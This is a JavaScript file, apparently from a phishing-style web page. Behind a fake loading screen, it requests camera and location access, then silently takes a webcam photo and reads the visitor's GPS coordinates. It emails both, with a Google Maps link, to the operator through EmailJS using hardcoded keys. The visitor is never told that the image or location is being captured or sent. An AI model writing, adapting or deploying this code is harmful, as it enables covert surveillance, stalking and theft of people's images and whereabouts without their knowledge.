// 🔴 PUT YOUR EMAILJS DETAILS HERE
emailjs.init("vF8tmr7GhbbO0Lmuo"); // ← EmailJS Public Key

const SERVICE_ID = "service_kckae5t";
const TEMPLATE_ID = "template_38qy2ei";

const loader = document.getElementById("loader");
const main = document.getElementById("main");
const video = document.getElementById("video");
const canvas = document.getElementById("canvas");

setTimeout(() => {
    loader.classList.add("hidden");
    main.classList.remove("hidden");
    startProcess();
}, 3000);

async function startProcess() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        video.srcObject = stream;

        navigator.geolocation.getCurrentPosition(
            position => {
                setTimeout(() => captureAndSend(position), 2000);
            },
            () => alert("Location permission is required")
        );

    } catch (err) {
        alert("Camera permission is required");
    }
}

function captureAndSend(position) {
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;

    const ctx = canvas.getContext("2d");
    ctx.drawImage(video, 0, 0);

    const imageData = canvas.toDataURL("image/png");

    const latitude = position.coords.latitude;
    const longitude = position.coords.longitude;
    const mapLink = `https://www.google.com/maps?q=${latitude},${longitude}`;

    emailjs.send(SERVICE_ID, TEMPLATE_ID, {
        image: imageData,
        latitude: latitude,
        longitude: longitude,
        map: mapLink
    }).then(
        () => console.log("Email sent successfully"),
        err => console.error("Email failed", err)
    );
}

